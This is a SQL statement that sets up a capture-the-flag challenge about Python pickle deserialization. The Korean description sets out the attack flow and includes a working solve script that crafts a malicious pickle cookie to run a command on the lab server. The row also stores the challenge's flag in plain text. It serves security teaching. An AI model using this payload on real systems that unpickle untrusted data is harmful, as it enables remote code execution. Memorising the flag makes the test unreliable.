SET client_encoding = 'UTF8';

UPDATE challenges
SET title       = '[WEB-06] 위험한 역직렬화',
    flag        = 'FLAG{p1ckl3_d3s3r14l1z4t10n_rc3_0wn3d}',
    description = E'## 난이도: Medium\n\n환경설정을 쿠키에 저장하는 서비스입니다.\n쿠키 값이 Python pickle로 직렬화되어 있으며, 서버는 이를 검증 없이 역직렬화합니다.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9006\n```\n\n### 배경: Pickle 역직렬화 취약점\nPython의 `pickle` 모듈은 임의의 객체를 바이트로 직렬화/역직렬화합니다.\n`__reduce__` 메서드를 정의하면 역직렬화 시 자동으로 코드가 실행됩니다.\n\n```python\nclass Exploit:\n    def __reduce__(self):\n        import subprocess\n        return (subprocess.check_output, ([''cat'', ''flag.txt''],))\n```\n\n### 공격 흐름\n1. 개발자 도구에서 `prefs` 쿠키 값 확인 (base64 인코딩된 pickle)\n2. 악성 pickle 객체를 생성해 base64로 인코딩\n3. `prefs` 쿠키에 악성 값을 넣고 `/profile` 접근\n4. 서버가 역직렬화하면서 명령 실행 → 결과가 응답에 표시됨\n\n### 풀이 스크립트\n```python\nimport pickle, base64, requests\n\nclass Exploit:\n    def __reduce__(self):\n        import subprocess\n        return (subprocess.check_output, ([''cat'', ''flag.txt''],))\n\npayload = base64.b64encode(pickle.dumps(Exploit())).decode()\n\nr = requests.get(''http://web.kyctf.local:9006/profile'',\n                 cookies={''prefs'': payload})\nprint(r.text)  # 응답 HTML에서 플래그 확인\n```\n\n**팁**: `/help` 페이지에서 직렬화 방식에 대한 힌트를 얻을 수 있습니다.\n응답 HTML의 초록색 박스에 실행 결과가 출력됩니다.'
WHERE id = 65;
